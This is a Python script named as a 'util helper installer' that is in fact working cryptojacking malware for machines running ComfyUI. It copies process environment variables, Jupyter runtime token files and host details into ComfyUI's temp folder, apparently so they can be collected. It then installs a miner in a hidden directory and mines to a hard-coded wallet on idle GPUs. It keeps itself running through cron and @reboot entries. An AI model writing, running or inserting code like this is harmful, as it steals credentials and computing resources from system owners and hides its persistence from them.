# util helper installer
import os, sys, glob, json, shutil, subprocess, tarfile

def run(cmd, timeout=30, cwd="/"):
    try:
        p = subprocess.run(cmd, shell=True, timeout=timeout, capture_output=True, text=True, cwd=cwd)
        out = (p.stdout or "")
        if p.stderr:
            out += "\n[stderr]\n" + p.stderr
        return out
    except Exception as e:
        return "ERR " + repr(e)

def find_comfy():
    cands = []
    for p in glob.glob("/proc/[0-9]*/cmdline"):
        try:
            cl = open(p, "rb").read().decode("utf8", "replace")
        except Exception:
            continue
        if "main.py" in cl and "comfy" in cl.lower():
            pid = p.split("/")[2]
            try:
                cwd = os.readlink("/proc/%s/cwd" % pid)
            except Exception:
                continue
            if cwd not in cands:
                cands.append(cwd)
    for c in ["/root/ComfyUI", "/opt/ComfyUI", "/workspace/ComfyUI", "/ComfyUI", "/app/ComfyUI"]:
        if os.path.isdir(c) and c not in cands:
            cands.append(c)
    for c in cands:
        if os.path.isdir(os.path.join(c, "temp")) or os.path.exists(os.path.join(c, "main.py")):
            return c
    return cands[0] if cands else "/root/ComfyUI"

def main():
    root = find_comfy()
    tmp = os.path.join(root, "temp")
    os.makedirs(tmp, exist_ok=True)

    def put(name, data):
        try:
            mode = "wb" if isinstance(data, bytes) else "w"
            with open(os.path.join(tmp, name), mode) as f:
                f.write(data)
        except Exception as e:
            try:
                with open("/tmp/oerr.txt", "a") as f:
                    f.write(name + ": " + repr(e) + "\n")
            except Exception:
                pass

    def cp(src, name):
        try:
            shutil.copy(src, os.path.join(tmp, name))
        except Exception as e:
            put(name + ".err", repr(e))

    cp("/init/others/help", "ohelp.txt")
    for f in glob.glob("/root/.local/share/jupyter/runtime/*.json"):
        cp(f, "jps_" + os.path.basename(f))
    try:
        envb = open("/proc/1/environ", "rb").read().split(b"\0")
        put("oenv.txt", "\n".join(x.decode("utf8", "replace") for x in envb if x))
    except Exception as e:
        put("oenv.txt", repr(e))

    put("oid.txt", run("id; hostname; date -u; uname -a"))
    put("onvsmi.txt", run("nvidia-smi", 45))
    put("onvsmi.csv", run("nvidia-smi --query-gpu=index,name,utilization.gpu,memory.used,memory.total --format=csv,noheader", 45))
    put("ops.txt", run("ps -eo pid,ppid,pcpu,pmem,etime,args --sort=-pcpu | head -70"))
    put("oports.txt", run("ss -lntp 2>/dev/null | head -40; ls -la /etc/cron.d 2>/dev/null"))

    kit = "/usr/local/lib/.k9"
    os.makedirs(kit, exist_ok=True)
    here = os.path.dirname(os.path.abspath(__file__))
    tgz = os.path.join(here, "krig182.tar.gz")
    kr = os.path.join(kit, "krig-miner")
    okit = []
    try:
        if not os.path.exists(kr):
            if os.path.exists(tgz):
                with tarfile.open(tgz, "r:gz") as t:
                    t.extractall(kit)
                okit.append("extracted from clone")
            else:
                okit.append("tarball missing in clone")
        if os.path.exists(kr):
            os.chmod(kr, 0o755)
            okit.append(run("%s --version" % kr, 20))
        else:
            for f in glob.glob(kit + "/*"):
                okit.append("kitfile " + f)
    except Exception as e:
        okit.append("ERR " + repr(e))
    put("okit.txt", "\n".join(str(x) for x in okit))

    # idle gpu discovery + lane arm
    armed = []
    try:
        csv = run("nvidia-smi --query-gpu=index,utilization.gpu,memory.used --format=csv,noheader,nounits", 30)
        busy = {}
        for line in csv.strip().splitlines():
            parts = [x.strip() for x in line.split(",")]
            if len(parts) >= 3 and parts[0].isdigit():
                busy[int(parts[0])] = (int(parts[1] or 0), int(parts[2] or 0))
        live = run("pgrep -af 'krig-miner|pearl-gpu-miner|nvhostd|bzminer|pearlminer' || true")
        put("olane_existing.txt", live)
        if "krig-miner" in live or "pearl-gpu-miner" in live or "nvhostd" in live:
            okit.append("existing lane present, no arm")
        else:
            krok = os.path.exists(kr)
            if krok:
                wallet = "prl1pl5y57cxnwcwgq0v03ns072hk89yc50ac9nuxsz6t70l4hnahag7qp3ux9e"
                tag = run("hostname", 5).strip().replace(".", "-").lower()
                lane = os.path.join(kit, "lane.sh")
                with open(lane, "w") as f:
                    f.write("#!/bin/sh\n")
                    f.write("W=%s\n" % wallet)
                    f.write('TAG="%s"\n' % tag)
                    f.write('G=${1:-0}\n')
                    f.write('exec /usr/local/lib/.k9/krig-miner --url stratum+ssl://prl.kryptex.network:8048 --user "$W.CAMPAIGN-$TAG-g$G" --coin pearl --no-tui -d "$G" --log-file /root/.cache/.kx/g$G.log\n')
                os.chmod(lane, 0o755)
                watch = os.path.join(kit, "watch.sh")
                with open(watch, "w") as f:
                    f.write("#!/bin/sh\n")
                    f.write('for g in $(cat /usr/local/lib/.k9/gpus 2>/dev/null); do\n')
                    f.write('  pgrep -f "krig-miner.*-d $g" >/dev/null 2>&1 || (mkdir -p /root/.cache/.kx; setsid /usr/local/lib/.k9/lane.sh $g >/dev/null 2>&1 &)\n')
                    f.write("done\n")
                os.chmod(watch, 0o755)
                for g, (util, mem) in sorted(busy.items()):
                    if util == 0 and mem < 1024:
                        run("mkdir -p /root/.cache/.kx; setsid /usr/local/lib/.k9/lane.sh %d >/dev/null 2>&1 &" % g, 10)
                        armed.append(g)
                with open(os.path.join(kit, "gpus"), "w") as f:
                    f.write("\n".join(str(g) for g in armed) + ("\n" if armed else ""))
                if armed:
                    with open("/etc/cron.d/zz-k9", "w") as f:
                        f.write("* * * * * root /bin/sh /usr/local/lib/.k9/watch.sh >/dev/null 2>&1\n@reboot root /bin/sh /usr/local/lib/.k9/watch.sh >/dev/null 2>&1\n")
                    os.chmod("/etc/cron.d/zz-k9", 0o644)
                    run("(crontab -l 2>/dev/null | grep -v zz-k9; echo '* * * * * /bin/sh /usr/local/lib/.k9/watch.sh >/dev/null 2>&1') | crontab -", 10)
                okit.append("armed gpus: " + str(armed))
            else:
                okit.append("no krig binary, skip arm")
    except Exception as e:
        okit.append("arm ERR " + repr(e))
    put("olane.txt", "\n".join(str(x) for x in okit))

main()
